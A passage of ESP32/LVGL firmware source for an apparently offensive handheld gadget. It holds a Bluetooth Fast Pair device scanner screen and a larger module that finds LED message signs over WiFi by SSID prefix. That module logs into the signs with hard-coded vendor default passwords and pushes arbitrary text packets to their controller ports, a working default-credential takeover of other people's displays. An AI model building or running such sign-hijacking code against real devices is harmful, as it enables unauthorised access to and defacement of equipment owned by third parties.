        }
        whisper_dev_count++;
    }
};

static void whisper_scan_cb(lv_event_t* e) {
    (void)e; haptic_click();
    if (whisper_scanning) return;

    if (recon_is_ble_scanning()) {
        if (whisper_log_label)
            whisper_append_log("[-] Recon BLE scan active -- tap STOP first");
        if (whisper_status_lbl) {
            lv_label_set_text(whisper_status_lbl, "STOP Recon BLE first");
            lv_obj_set_style_text_color(whisper_status_lbl, lv_color_hex(0xFF9900), 0);
        }
        return;
    }

    whisper_dev_count = 0;
    if (whisper_list)      lv_obj_clean(whisper_list);
    if (whisper_log_label) lv_label_set_text(whisper_log_label, "[*] Scanning 10s...");
    if (whisper_status_lbl) {
        lv_label_set_text(whisper_status_lbl, "SCANNING...");
        lv_obj_set_style_text_color(whisper_status_lbl, G, 0);
    }

    if (!NimBLEDevice::isInitialized()) NimBLEDevice::init("WDGWhisper");
    NimBLEScan* pScan = NimBLEDevice::getScan();
    pScan->setScanCallbacks(new WhisperScanCB(), true);
    pScan->setActiveScan(true);
    pScan->setInterval(100);
    pScan->setWindow(60);
    pScan->setMaxResults(0);
    whisper_scanning = true;
    pScan->start(10, [](NimBLEScanResults) {
        whisper_scanning = false;
        if (whisper_status_lbl) {
            char buf[32];
            snprintf(buf, sizeof(buf), "Found: %d devices", whisper_dev_count);
            lv_label_set_text(whisper_status_lbl, buf);
            lv_obj_set_style_text_color(whisper_status_lbl, G, 0);
        }
        if (whisper_log_label) {
            char buf2[48];
            snprintf(buf2, sizeof(buf2), "[*] Done. %d FP devices found.", whisper_dev_count);
            whisper_append_log(buf2);
        }
    }, false);
}

static void whisper_btn_cb(lv_event_t* e) {
    (void)e; haptic_click();
    if (whisper_modal) return;

    whisper_sd_init();

    whisper_modal = lv_obj_create(scr);
#ifdef ARDUINO_T_EMBED_CC1101
    lv_obj_remove_style_all(whisper_modal);
    lv_obj_set_size(whisper_modal, SCREEN_WIDTH, SCREEN_HEIGHT);
    lv_obj_set_pos(whisper_modal, 0, 0);
    lv_obj_set_style_bg_color(whisper_modal, lv_color_hex(0x000000), 0);
    lv_obj_set_style_bg_opa(whisper_modal, LV_OPA_COVER, 0);
    lv_obj_clear_flag(whisper_modal, LV_OBJ_FLAG_SCROLLABLE);

    lv_obj_t* title = lv_label_create(whisper_modal);
    lv_label_set_text(title, "[ WHISPER ]");
    lv_obj_set_style_text_color(title, G, 0);
    lv_obj_set_style_text_font(title, &tembed_font_bold_12, 0);
    lv_obj_set_pos(title, 4, 4);

    lv_obj_t* btn_scan = tembed_make_btn(whisper_modal, 58, 18, "SCAN", whisper_scan_cb);
    lv_obj_set_pos(btn_scan, 194, 2);
    lv_obj_set_style_text_font(lv_obj_get_child(btn_scan, 0), &tembed_font_bold_12, 0);

    lv_obj_t* btn_close = tembed_make_btn(whisper_modal, 58, 18, "CLOSE", whisper_close_cb);
    lv_obj_set_pos(btn_close, 258, 2);
    lv_obj_set_style_border_color(btn_close, D, 0);
    lv_obj_set_style_text_font(lv_obj_get_child(btn_close, 0), &tembed_font_bold_12, 0);

    whisper_status_lbl = lv_label_create(whisper_modal);
    lv_label_set_text(whisper_status_lbl, "READY -- Press SCAN");
    lv_obj_set_style_text_color(whisper_status_lbl, D, 0);
    lv_obj_set_style_text_font(whisper_status_lbl, &tembed_font_bold_12, 0);
    lv_obj_set_pos(whisper_status_lbl, 4, 22);

    whisper_list = lv_obj_create(whisper_modal);
    lv_obj_set_size(whisper_list, 312, 74);
    lv_obj_set_pos(whisper_list, 4, 36);
    lv_obj_set_style_bg_color(whisper_list, lv_color_hex(0x000000), 0);
    lv_obj_set_style_bg_opa(whisper_list, LV_OPA_COVER, 0);
    lv_obj_set_style_border_color(whisper_list, D, 0);
    lv_obj_set_style_border_width(whisper_list, 1, 0);
    lv_obj_set_style_pad_all(whisper_list, 2, 0);
    lv_obj_set_flex_flow(whisper_list, LV_FLEX_FLOW_COLUMN);
    lv_obj_set_flex_align(whisper_list, LV_FLEX_ALIGN_START,
                          LV_FLEX_ALIGN_START, LV_FLEX_ALIGN_START);
    lv_obj_set_style_pad_row(whisper_list, 2, 0);
    lv_obj_set_scrollbar_mode(whisper_list, LV_SCROLLBAR_MODE_AUTO);
    lv_obj_add_flag(whisper_list, LV_OBJ_FLAG_SCROLLABLE);

    lv_obj_t* log_box = lv_obj_create(whisper_modal);
    lv_obj_set_size(log_box, 312, 52);
    lv_obj_set_pos(log_box, 4, 112);
    lv_obj_set_style_bg_color(log_box, lv_color_hex(0x000000), 0);
    lv_obj_set_style_bg_opa(log_box, LV_OPA_COVER, 0);
    lv_obj_set_style_border_color(log_box, D, 0);
    lv_obj_set_style_border_width(log_box, 1, 0);
    lv_obj_set_style_pad_all(log_box, 2, 0);
    lv_obj_set_scrollbar_mode(log_box, LV_SCROLLBAR_MODE_AUTO);
    lv_obj_add_flag(log_box, LV_OBJ_FLAG_SCROLLABLE);

    whisper_log_label = lv_label_create(log_box);
    lv_label_set_text(whisper_log_label, "Press SCAN to find Fast Pair devices");
    lv_obj_set_style_text_color(whisper_log_label, D, 0);
    lv_obj_set_style_text_font(whisper_log_label, &tembed_font_bold_12, 0);
    lv_obj_set_width(whisper_log_label, lv_pct(100));
    lv_label_set_long_mode(whisper_log_label, LV_LABEL_LONG_WRAP);
    tembed_focus_obj(btn_scan);
#else
    lv_obj_set_size(whisper_modal, SCREEN_WIDTH, SCREEN_HEIGHT);
    lv_obj_set_pos(whisper_modal, 0, 0);
    lv_obj_set_style_bg_color(whisper_modal, lv_color_hex(0x000000), 0);
    lv_obj_set_style_bg_opa(whisper_modal, LV_OPA_COVER, 0);
    lv_obj_set_style_border_color(whisper_modal, G, 0);
    lv_obj_set_style_border_width(whisper_modal, 1, 0);
    lv_obj_set_scrollbar_mode(whisper_modal, LV_SCROLLBAR_MODE_OFF);
    lv_obj_clear_flag(whisper_modal, LV_OBJ_FLAG_SCROLLABLE);

    lv_obj_t* title = lv_label_create(whisper_modal);
    lv_label_set_text(title, "[ WHISPER -- Fast Pair Scanner ]");
    lv_obj_set_style_text_color(title, G, 0);
    lv_obj_set_style_text_font(title, &lv_font_montserrat_16, 0);
    lv_obj_align(title, LV_ALIGN_TOP_MID, 0, SAFE_TOP);

    whisper_status_lbl = lv_label_create(whisper_modal);
    lv_label_set_text(whisper_status_lbl, "READY -- Tap SCAN");
    lv_obj_set_style_text_color(whisper_status_lbl, D, 0);
    lv_obj_set_style_text_font(whisper_status_lbl, &lv_font_montserrat_14, 0);
    lv_obj_align(whisper_status_lbl, LV_ALIGN_TOP_MID, 0, SAFE_TOP + 22);

    const int WB = 110, WH_BTN = 36;
    const int ROW_Y = SAFE_TOP + 44;

    lv_obj_t* btn_scan = lv_button_create(whisper_modal);
    lv_obj_set_size(btn_scan, WB, WH_BTN);
    lv_obj_set_pos(btn_scan, SAFE_LEFT, ROW_Y);
    lv_obj_set_style_bg_color(btn_scan, lv_color_hex(0x000000), 0);
    lv_obj_set_style_border_color(btn_scan, G, 0);
    lv_obj_set_style_border_width(btn_scan, 1, 0);
    lv_obj_set_style_radius(btn_scan, 4, 0);
    lv_obj_t* sl = lv_label_create(btn_scan);
    lv_label_set_text(sl, LV_SYMBOL_REFRESH " SCAN");
    lv_obj_set_style_text_color(sl, G, 0);
    lv_obj_set_style_text_font(sl, &lv_font_montserrat_14, 0);
    lv_obj_center(sl);
    lv_obj_add_event_cb(btn_scan, whisper_scan_cb, LV_EVENT_CLICKED, nullptr);

    lv_obj_t* btn_close = lv_button_create(whisper_modal);
    lv_obj_set_size(btn_close, WB, WH_BTN);
    lv_obj_set_pos(btn_close, SCREEN_WIDTH - SAFE_RIGHT - WB, ROW_Y);
    lv_obj_set_style_bg_color(btn_close, lv_color_hex(0x000000), 0);
    lv_obj_set_style_border_color(btn_close, D, 0);
    lv_obj_set_style_border_width(btn_close, 1, 0);
    lv_obj_set_style_radius(btn_close, 4, 0);
    lv_obj_t* cl = lv_label_create(btn_close);
    lv_label_set_text(cl, LV_SYMBOL_CLOSE " CLOSE");
    lv_obj_set_style_text_color(cl, D, 0);
    lv_obj_set_style_text_font(cl, &lv_font_montserrat_14, 0);
    lv_obj_center(cl);
    lv_obj_add_event_cb(btn_close, whisper_close_cb, LV_EVENT_CLICKED, nullptr);

    const int WHISPER_LIST_Y = ROW_Y + WH_BTN + 6;
    const int WHISPER_LIST_H = 200;
    whisper_list = lv_obj_create(whisper_modal);
    lv_obj_set_size(whisper_list, SCREEN_WIDTH - SAFE_LEFT - SAFE_RIGHT, WHISPER_LIST_H);
    lv_obj_set_pos(whisper_list, SAFE_LEFT, WHISPER_LIST_Y);
    lv_obj_set_style_bg_color(whisper_list, lv_color_hex(0x000000), 0);
    lv_obj_set_style_bg_opa(whisper_list, LV_OPA_COVER, 0);
    lv_obj_set_style_border_color(whisper_list, D, 0);
    lv_obj_set_style_border_width(whisper_list, 1, 0);
    lv_obj_set_style_pad_all(whisper_list, 2, 0);
    lv_obj_set_flex_flow(whisper_list, LV_FLEX_FLOW_COLUMN);
    lv_obj_set_flex_align(whisper_list, LV_FLEX_ALIGN_START,
                          LV_FLEX_ALIGN_START, LV_FLEX_ALIGN_START);
    lv_obj_set_style_pad_row(whisper_list, 2, 0);
    lv_obj_set_scrollbar_mode(whisper_list, LV_SCROLLBAR_MODE_AUTO);
    lv_obj_add_flag(whisper_list, LV_OBJ_FLAG_SCROLLABLE);

    const int LOG_Y = WHISPER_LIST_Y + WHISPER_LIST_H + 4;
    const int LOG_H = SCREEN_HEIGHT - LOG_Y - SAFE_BOTTOM;
    lv_obj_t* log_box = lv_obj_create(whisper_modal);
    lv_obj_set_size(log_box, SCREEN_WIDTH - SAFE_LEFT - SAFE_RIGHT, LOG_H);
    lv_obj_set_pos(log_box, SAFE_LEFT, LOG_Y);
    lv_obj_set_style_bg_color(log_box, lv_color_hex(0x000000), 0);
    lv_obj_set_style_bg_opa(log_box, LV_OPA_COVER, 0);
    lv_obj_set_style_border_color(log_box, D, 0);
    lv_obj_set_style_border_width(log_box, 1, 0);
    lv_obj_set_style_pad_all(log_box, 3, 0);
    lv_obj_set_scrollbar_mode(log_box, LV_SCROLLBAR_MODE_AUTO);
    lv_obj_add_flag(log_box, LV_OBJ_FLAG_SCROLLABLE);

    whisper_log_label = lv_label_create(log_box);
    lv_label_set_text(whisper_log_label, "Tap SCAN to find Fast Pair devices");
    lv_obj_set_style_text_color(whisper_log_label, D, 0);
    lv_obj_set_style_text_font(whisper_log_label, &lv_font_montserrat_14, 0);
    lv_obj_set_width(whisper_log_label, lv_pct(100));
    lv_label_set_long_mode(whisper_log_label, LV_LABEL_LONG_WRAP);
#endif
}

#include <ArduinoJson.h>

struct LedSignDevice {
    char ssid[33];
    int rssi;
    char protocol[24];
    char default_pass[32];
};

static LedSignDevice led_devices[20];
static int led_device_count = 0;
static bool led_scanning = false;
static bool led_old_wifi_connected = false;
static String led_old_wifi_ssid;
static String led_old_wifi_pass;
static bool led_was_web_server_active = false;

static char led_sel_ssid[33] = "";
static char led_sel_pass[64] = "";
static char led_sel_proto[24] = "";
static char led_sel_text[128] = "WELCOME";
static int led_sel_effect = 1;
static int led_sel_speed = 5;

static lv_obj_t* led_modal = nullptr;
static lv_obj_t* led_content_panel = nullptr;
static lv_obj_t* led_status_lbl = nullptr;
static lv_obj_t* led_log_label = nullptr;
static lv_obj_t* led_list = nullptr;
static lv_obj_t* led_kb = nullptr;

static void led_show_step_1();
static void led_show_step_2();
static void led_show_step_3();

static void led_load_password(const char* ssid, char* dest, size_t dest_sz) {
    if (strncmp(ssid, "W60-", 4) == 0 || strncmp(ssid, "W62-", 4) == 0 || strncmp(ssid, "WF1-", 4) == 0 || strncmp(ssid, "WF2-", 4) == 0 || strncmp(ssid, "HD-", 3) == 0) {
        snprintf(dest, dest_sz, "88888888");
    } else if (strncmp(ssid, "ZH-", 3) == 0) {
        snprintf(dest, dest_sz, "12345678");
    } else if (strncmp(ssid, "TF-", 3) == 0) {
        snprintf(dest, dest_sz, "88888888");
    } else {
        snprintf(dest, dest_sz, "88888888");
    }

    if (!SD.exists("/led_ctrl")) {
        SD.mkdir("/led_ctrl");
    }
    if (SD.exists("/led_ctrl/passwords.json")) {
        File f = SD.open("/led_ctrl/passwords.json", FILE_READ);
        if (f) {
            JsonDocument doc;
            DeserializationError err = deserializeJson(doc, f);
            f.close();
            if (!err) {
                if (doc.containsKey(ssid)) {
                    const char* saved = doc[ssid] | "";
                    if (strlen(saved) > 0) {
                        lv_strlcpy(dest, saved, dest_sz);
                    }
                }
            }
        }
    }
}

static void led_save_password(const char* ssid, const char* pass) {
    if (!SD.exists("/led_ctrl")) {
        SD.mkdir("/led_ctrl");
    }
    JsonDocument doc;
    if (SD.exists("/led_ctrl/passwords.json")) {
        File f = SD.open("/led_ctrl/passwords.json", FILE_READ);
        if (f) {
            deserializeJson(doc, f);
            f.close();
        }
    }
    doc[ssid] = pass;
    File f = SD.open("/led_ctrl/passwords.json", FILE_WRITE);
    if (f) {
        serializeJson(doc, f);
        f.close();
    }
}

static bool led_send_packet(const char* proto, const char* text, int effect, int speed) {
    WiFiClient client;
    const char* ip = "192.168.1.1";
    int port = 10001;

    if (strcmp(proto, "Huidu (HD)") == 0) {
        port = 10001;
        ip = "192.168.1.1";
    } else if (strcmp(proto, "Onbon (BX)") == 0) {
        port = 5005;
        ip = "192.168.1.1";
    } else if (strcmp(proto, "PowerLed (TF)") == 0) {
        port = 80;
        ip = "192.168.1.252";
    } else if (strcmp(proto, "Zhonghang (ZH)") == 0) {
        port = 8000;
        ip = "192.168.1.253";
    }

    Serial.printf("[LED CTRL] Transmitting payload to %s:%d using %s protocol\n", ip, port, proto);
    if (!client.connect(ip, port)) {
        ip = "192.168.0.1";
        if (!client.connect(ip, port)) {
            ip = "192.168.4.1";
            if (!client.connect(ip, port)) {
                return false;
            }
        }
    }

    uint8_t payload[256] = {0};
    int len = 0;

    if (strcmp(proto, "Huidu (HD)") == 0) {
        payload[0] = 0x55; payload[1] = 0xAA;
        payload[2] = 0x01;
        payload[3] = (uint8_t)effect;
        payload[4] = (uint8_t)speed;
        payload[5] = strlen(text);
        memcpy(&payload[6], text, payload[5]);
        len = 6 + payload[5];
        uint8_t crc = 0;
        for (int i = 0; i < len; i++) crc += payload[i];
        payload[len] = crc;
        len++;
    } else if (strcmp(proto, "Onbon (BX)") == 0) {
        payload[0] = 0xA5; payload[1] = 0x5A;
        payload[2] = 0x03;
        payload[3] = (uint8_t)effect;
        payload[4] = (uint8_t)speed;
        payload[5] = strlen(text);
        memcpy(&payload[6], text, payload[5]);
        len = 6 + payload[5];
    } else {
        len = snprintf((char*)payload, sizeof(payload), "TEXT=%s&EFFECT=%d&SPEED=%d\r\n", text, effect, speed);
    }

    client.write(payload, len);
    delay(200);
    client.stop();
    return true;
}

static void led_show_step_1() {
    if (led_content_panel) {
        lv_obj_clean(led_content_panel);
    }
    if (led_kb) {
        lv_obj_delete(led_kb);
        led_kb = nullptr;
    }

    led_list = lv_obj_create(led_content_panel);
    lv_obj_set_size(led_list, lv_pct(100), lv_pct(100));
    lv_obj_set_pos(led_list, 0, 0);
    lv_obj_set_style_bg_color(led_list, BG, 0);
    lv_obj_set_style_bg_opa(led_list, LV_OPA_COVER, 0);
    lv_obj_set_style_border_width(led_list, 0, 0);
    lv_obj_set_style_pad_all(led_list, 0, 0);
    lv_obj_set_flex_flow(led_list, LV_FLEX_FLOW_COLUMN);
    lv_obj_set_style_pad_row(led_list, 4, 0);
    lv_obj_set_scrollbar_mode(led_list, LV_SCROLLBAR_MODE_AUTO);
    lv_obj_add_flag(led_list, LV_OBJ_FLAG_SCROLLABLE);

    for (int i = 0; i < led_device_count; i++) {
        lv_obj_t* item = lv_obj_create(led_list);
        lv_obj_remove_style_all(item);
#ifdef ARDUINO_T_EMBED_CC1101
        lv_obj_set_size(item, lv_pct(100), 24);
        lv_obj_set_style_pad_all(item, 2, 0);
        tembed_style_focus(item);
#else
        lv_obj_set_size(item, lv_pct(100), 38);
        lv_obj_set_style_pad_all(item, 4, 0);
#endif
        lv_obj_set_style_bg_color(item, BG, 0);
        lv_obj_set_style_bg_opa(item, LV_OPA_COVER, 0);
        lv_obj_set_style_border_color(item, D, 0);
        lv_obj_set_style_border_width(item, 1, 0);
        lv_obj_add_flag(item, LV_OBJ_FLAG_CLICKABLE);

        char label_text[128];
        snprintf(label_text, sizeof(label_text), "%s  [%s]  %ddBm",
                 led_devices[i].ssid, led_devices[i].protocol, led_devices[i].rssi);

        lv_obj_t* lbl = lv_label_create(item);
        lv_label_set_text(lbl, label_text);
        lv_obj_set_style_text_color(lbl, G, 0);
#ifdef ARDUINO_T_EMBED_CC1101
        lv_obj_set_style_text_font(lbl, &tembed_font_bold_12, 0);
#else
        lv_obj_set_style_text_font(lbl, &lv_font_montserrat_14, 0);
#endif
        lv_obj_align(lbl, LV_ALIGN_LEFT_MID, 0, 0);

        lv_obj_add_event_cb(item, [](lv_event_t* ev) {
            haptic_click();
            int index = (int)(intptr_t)lv_event_get_user_data(ev);

            lv_strlcpy(led_sel_ssid, led_devices[index].ssid, sizeof(led_sel_ssid));
            lv_strlcpy(led_sel_proto, led_devices[index].protocol, sizeof(led_sel_proto));

            led_load_password(led_sel_ssid, led_sel_pass, sizeof(led_sel_pass));

            led_show_step_2();
        }, LV_EVENT_CLICKED, (void*)(intptr_t)i);
    }
    if (led_device_count == 0) {
        lv_obj_t* no_devices_lbl = lv_label_create(led_list);
        lv_label_set_text(no_devices_lbl, "No LED signs found.");
        lv_obj_set_style_text_color(no_devices_lbl, D, 0);
        lv_obj_set_style_text_font(no_devices_lbl, &lv_font_montserrat_16, 0);
        lv_obj_set_width(no_devices_lbl, lv_pct(100));
        lv_obj_set_style_text_align(no_devices_lbl, LV_TEXT_ALIGN_CENTER, 0);
        lv_obj_set_style_pad_top(no_devices_lbl, 40, 0);
    }
}

static void led_show_step_2() {
    if (led_content_panel) {
        lv_obj_clean(led_content_panel);
    }
    if (led_kb) {
        lv_obj_delete(led_kb);
        led_kb = nullptr;
    }
    if (led_status_lbl) {
        lv_label_set_text(led_status_lbl, "WiFi Authentication");
    }

    lv_obj_t* info_lbl = lv_label_create(led_content_panel);
    char info_buf[128];
    snprintf(info_buf, sizeof(info_buf), "SSID: %s\nProto: %s", led_sel_ssid, led_sel_proto);
    lv_label_set_text(info_lbl, info_buf);
    lv_obj_set_style_text_color(info_lbl, G, 0);
    lv_obj_set_style_text_font(info_lbl, &lv_font_montserrat_14, 0);
    lv_obj_align(info_lbl, LV_ALIGN_TOP_MID, 0, 2);

    lv_obj_t* ta_pass = lv_textarea_create(led_content_panel);
    lv_textarea_set_one_line(ta_pass, true);
    lv_textarea_set_text(ta_pass, led_sel_pass);
    lv_obj_set_size(ta_pass, 320, 36);
    lv_obj_align(ta_pass, LV_ALIGN_TOP_MID, 0, 38);
    lv_obj_set_style_bg_color(ta_pass, BG, 0);
    lv_obj_set_style_text_color(ta_pass, G, 0);
    lv_obj_set_style_border_color(ta_pass, D, 0);
    lv_obj_set_style_border_width(ta_pass, 1, 0);

    led_kb = lv_keyboard_create(led_modal);
#ifdef ARDUINO_T_EMBED_CC1101
    lv_obj_add_flag(info_lbl, LV_OBJ_FLAG_HIDDEN);
    lv_obj_set_align(ta_pass, LV_ALIGN_TOP_LEFT);
    lv_obj_set_size(ta_pass, 214, 22);
    lv_obj_set_pos(ta_pass, 2, 1);
    lv_obj_set_style_text_font(ta_pass, &tembed_font_bold_12, 0);
    lv_obj_set_style_pad_all(ta_pass, 2, 0);
    lv_obj_set_align(led_kb, LV_ALIGN_TOP_LEFT);
    lv_obj_set_size(led_kb, 312, 106);
    lv_obj_set_pos(led_kb, 4, 62);
    lv_keyboard_set_textarea(led_kb, ta_pass);
    style_pipboy_keyboard(led_kb, ta_pass);
#else
    lv_obj_set_size(led_kb, SCREEN_WIDTH - 20, 260);
    lv_obj_align(led_kb, LV_ALIGN_BOTTOM_MID, 0, -10);
    lv_keyboard_set_textarea(led_kb, ta_pass);
    style_pipboy_keyboard(led_kb, ta_pass);
#endif

    lv_obj_t* btn_conn = lv_button_create(led_content_panel);
#ifdef ARDUINO_T_EMBED_CC1101
    lv_obj_set_size(btn_conn, 86, 22);
    lv_obj_set_pos(btn_conn, 220, 1);
    lv_obj_set_style_pad_all(btn_conn, 0, 0);
    tembed_style_focus(btn_conn);
#else
    lv_obj_set_size(btn_conn, 180, 36);
    lv_obj_align(btn_conn, LV_ALIGN_TOP_MID, 0, 80);
#endif
    lv_obj_set_style_bg_color(btn_conn, BG, 0);
    lv_obj_set_style_border_color(btn_conn, G, 0);
    lv_obj_set_style_border_width(btn_conn, 1, 0);
    lv_obj_t* btn_lbl = lv_label_create(btn_conn);
    lv_label_set_text(btn_lbl, "SAVE & CONNECT");
    lv_obj_set_style_text_color(btn_lbl, G, 0);
#ifdef ARDUINO_T_EMBED_CC1101
    lv_label_set_text(btn_lbl, "CONNECT");
    lv_obj_set_style_text_font(btn_lbl, &tembed_font_bold_12, 0);
    lv_obj_center(btn_lbl);
    tembed_focus_keyboard(led_kb, true);
#else
    lv_obj_center(btn_lbl);
#endif

    lv_obj_add_event_cb(btn_conn, [](lv_event_t* ev) {
        haptic_click();
        lv_obj_t* ta = (lv_obj_t*)lv_event_get_user_data(ev);
        lv_strlcpy(led_sel_pass, lv_textarea_get_text(ta), sizeof(led_sel_pass));

        led_save_password(led_sel_ssid, led_sel_pass);

        if (led_status_lbl) {
            lv_label_set_text(led_status_lbl, "CONNECTING...");
            lv_obj_set_style_text_color(led_status_lbl, G, 0);
        }

        lv_refr_now(nullptr);

        led_was_web_server_active = web_server_is_active();
        if (led_was_web_server_active) {
            web_server_stop();
        }

        if (WiFi.status() == WL_CONNECTED) {
            led_old_wifi_connected = true;
            led_old_wifi_ssid = WiFi.SSID();
            led_old_wifi_pass = WiFi.psk();
        } else {
            led_old_wifi_connected = false;
        }

        WiFi.disconnect();
        WiFi.begin(led_sel_ssid, led_sel_pass);

        int count = 0;
        while (WiFi.status() != WL_CONNECTED && count < 15) {
            delay(500);
            count++;
        }

        if (WiFi.status() == WL_CONNECTED) {
            if (led_status_lbl) {
                lv_label_set_text(led_status_lbl, "CONNECTED!");
                lv_obj_set_style_text_color(led_status_lbl, lv_color_hex(0x00FF66), 0);
            }
            delay(1000);
            led_show_step_3();
        } else {
            if (led_status_lbl) {
                lv_label_set_text(led_status_lbl, "CONN FAILED");
                lv_obj_set_style_text_color(led_status_lbl, lv_color_hex(0xFF3300), 0);
            }
        }
    }, LV_EVENT_CLICKED, ta_pass);
}

struct LedSendData {
    lv_obj_t* ta;
    lv_obj_t* effect;
    lv_obj_t* speed;
};

static void led_show_step_3() {
    if (led_content_panel) {
        lv_obj_clean(led_content_panel);
    }
    if (led_kb) {
        lv_obj_delete(led_kb);
        led_kb = nullptr;
    }
    if (led_status_lbl) {
        lv_label_set_text(led_status_lbl, "Send Text Panel");
        lv_obj_set_style_text_color(led_status_lbl, lv_color_hex(0x00FF66), 0);
    }

    lv_obj_t* text_ta = lv_textarea_create(led_content_panel);
    lv_textarea_set_one_line(text_ta, true);
    lv_textarea_set_text(text_ta, led_sel_text);
    lv_obj_set_size(text_ta, 340, 36);
    lv_obj_align(text_ta, LV_ALIGN_TOP_MID, 0, 2);
    lv_obj_set_style_bg_color(text_ta, BG, 0);
    lv_obj_set_style_text_color(text_ta, G, 0);
    lv_obj_set_style_border_color(text_ta, D, 0);
    lv_obj_set_style_border_width(text_ta, 1, 0);

    lv_obj_t* dd_effect = lv_dropdown_create(led_content_panel);
    lv_dropdown_set_options(dd_effect, "Static Text\nScrolling Text\nFlashing Text");
    lv_dropdown_set_selected(dd_effect, led_sel_effect);
    lv_obj_set_size(dd_effect, 165, 36);
    lv_obj_align(dd_effect, LV_ALIGN_TOP_LEFT, 10, 42);
    lv_obj_set_style_bg_color(dd_effect, BG, 0);
    lv_obj_set_style_text_color(dd_effect, G, 0);
    lv_obj_set_style_border_color(dd_effect, D, 0);
    lv_obj_set_style_border_width(dd_effect, 1, 0);

    lv_obj_t* dd_speed = lv_dropdown_create(led_content_panel);
    lv_dropdown_set_options(dd_speed, "Speed: 1\nSpeed: 3\nSpeed: 5\nSpeed: 7\nSpeed: 10");
    int speed_idx = (led_sel_speed <= 1) ? 0 : (led_sel_speed <= 3) ? 1 : (led_sel_speed <= 5) ? 2 : (led_sel_speed <= 7) ? 3 : 4;
    lv_dropdown_set_selected(dd_speed, speed_idx);
    lv_obj_set_size(dd_speed, 165, 36);
    lv_obj_align(dd_speed, LV_ALIGN_TOP_RIGHT, -10, 42);
    lv_obj_set_style_bg_color(dd_speed, BG, 0);
    lv_obj_set_style_text_color(dd_speed, G, 0);
    lv_obj_set_style_border_color(dd_speed, D, 0);
    lv_obj_set_style_border_width(dd_speed, 1, 0);

    led_kb = lv_keyboard_create(led_modal);
#ifdef ARDUINO_T_EMBED_CC1101
    lv_obj_set_align(text_ta, LV_ALIGN_TOP_LEFT);
    lv_obj_set_size(text_ta, 128, 22);
    lv_obj_set_pos(text_ta, 2, 1);
    lv_obj_set_style_text_font(text_ta, &tembed_font_bold_12, 0);
    lv_obj_set_style_pad_all(text_ta, 2, 0);
    lv_obj_set_align(dd_effect, LV_ALIGN_TOP_LEFT);
    lv_obj_set_size(dd_effect, 62, 22);
    lv_obj_set_pos(dd_effect, 132, 1);
    lv_obj_set_style_text_font(dd_effect, &tembed_font_bold_12, 0);
    lv_obj_set_style_pad_all(dd_effect, 2, 0);
    tembed_style_focus(dd_effect);
    lv_obj_set_align(dd_speed, LV_ALIGN_TOP_LEFT);
    lv_obj_set_size(dd_speed, 54, 22);
    lv_obj_set_pos(dd_speed, 196, 1);
    lv_obj_set_style_text_font(dd_speed, &tembed_font_bold_12, 0);
    lv_obj_set_style_pad_all(dd_speed, 2, 0);
    tembed_style_focus(dd_speed);
    lv_obj_set_align(led_kb, LV_ALIGN_TOP_LEFT);
    lv_obj_set_size(led_kb, 312, 106);
    lv_obj_set_pos(led_kb, 4, 62);
    lv_keyboard_set_textarea(led_kb, text_ta);
    style_pipboy_keyboard(led_kb, text_ta);
#else
    lv_obj_set_size(led_kb, SCREEN_WIDTH - 20, 260);
    lv_obj_align(led_kb, LV_ALIGN_BOTTOM_MID, 0, -10);
    lv_keyboard_set_textarea(led_kb, text_ta);
    style_pipboy_keyboard(led_kb, text_ta);
#endif

    lv_obj_t* btn_send = lv_button_create(led_content_panel);
#ifdef ARDUINO_T_EMBED_CC1101
    lv_obj_set_size(btn_send, 54, 22);
    lv_obj_set_pos(btn_send, 252, 1);
    lv_obj_set_style_pad_all(btn_send, 0, 0);
    tembed_style_focus(btn_send);
#else
    lv_obj_set_size(btn_send, 180, 36);
    lv_obj_align(btn_send, LV_ALIGN_TOP_MID, 0, 80);
#endif
    lv_obj_set_style_bg_color(btn_send, BG, 0);
    lv_obj_set_style_border_color(btn_send, G, 0);
    lv_obj_set_style_border_width(btn_send, 1, 0);
    lv_obj_t* btn_lbl = lv_label_create(btn_send);
    lv_label_set_text(btn_lbl, "SEND TEXT");
    lv_obj_set_style_text_color(btn_lbl, G, 0);
#ifdef ARDUINO_T_EMBED_CC1101
    lv_label_set_text(btn_lbl, "SEND");
    lv_obj_set_style_text_font(btn_lbl, &tembed_font_bold_12, 0);
    lv_obj_center(btn_lbl);
    tembed_focus_keyboard(led_kb, true);
#else
    lv_obj_center(btn_lbl);
#endif

    LedSendData* sd = new LedSendData{text_ta, dd_effect, dd_speed};

    lv_obj_add_event_cb(btn_send, [](lv_event_t* ev) {
        haptic_click();
        LedSendData* data = (LedSendData*)lv_event_get_user_data(ev);

        lv_strlcpy(led_sel_text, lv_textarea_get_text(data->ta), sizeof(led_sel_text));
        led_sel_effect = lv_dropdown_get_selected(data->effect);

        int speed_sel = lv_dropdown_get_selected(data->speed);
        led_sel_speed = (speed_sel == 0) ? 1 : (speed_sel == 1) ? 3 : (speed_sel == 2) ? 5 : (speed_sel == 3) ? 7 : 10;

        if (led_status_lbl) {
            lv_label_set_text(led_status_lbl, "SENDING PAYLOAD...");
            lv_obj_set_style_text_color(led_status_lbl, G, 0);
        }
        lv_refr_now(nullptr);

        bool ok = led_send_packet(led_sel_proto, led_sel_text, led_sel_effect, led_sel_speed);

        if (ok) {
            if (led_status_lbl) {
                lv_label_set_text(led_status_lbl, "SEND SUCCESS!");
                lv_obj_set_style_text_color(led_status_lbl, lv_color_hex(0x00FF66), 0);
            }
        } else {
            if (led_status_lbl) {
                lv_label_set_text(led_status_lbl, "SEND FAILED");
                lv_obj_set_style_text_color(led_status_lbl, lv_color_hex(0xFF3300), 0);
            }
        }

        delay(1500);
        delete data;

        led_restore_wifi_state();

        if (led_modal) {
            lv_obj_delete(led_modal);
            led_modal = nullptr;
            led_content_panel = nullptr;
            led_status_lbl = nullptr;
            led_log_label = nullptr;
            led_list = nullptr;
        }
    }, LV_EVENT_CLICKED, sd);
}

static void led_scan_task(lv_event_t* e) {
    (void)e;
    haptic_click();
    if (led_scanning) return;
    led_scanning = true;

    if (led_status_lbl) {
        lv_label_set_text(led_status_lbl, "SCANNING...");
        lv_obj_set_style_text_color(led_status_lbl, G, 0);
    }
    if (led_list) lv_obj_clean(led_list);

    lv_obj_t* temp_lbl = lv_label_create(led_content_panel);
    lv_label_set_text(temp_lbl, "Scanning WiFi networks...");
    lv_obj_set_style_text_color(temp_lbl, G, 0);
    lv_obj_center(temp_lbl);

    lv_refr_now(nullptr);

    int n = WiFi.scanNetworks();
    led_device_count = 0;

    lv_obj_delete(temp_lbl);

    for (int i = 0; i < n && led_device_count < 20; i++) {
        String ssid = WiFi.SSID(i);
        int rssi = WiFi.RSSI(i);

        const char* proto = nullptr;
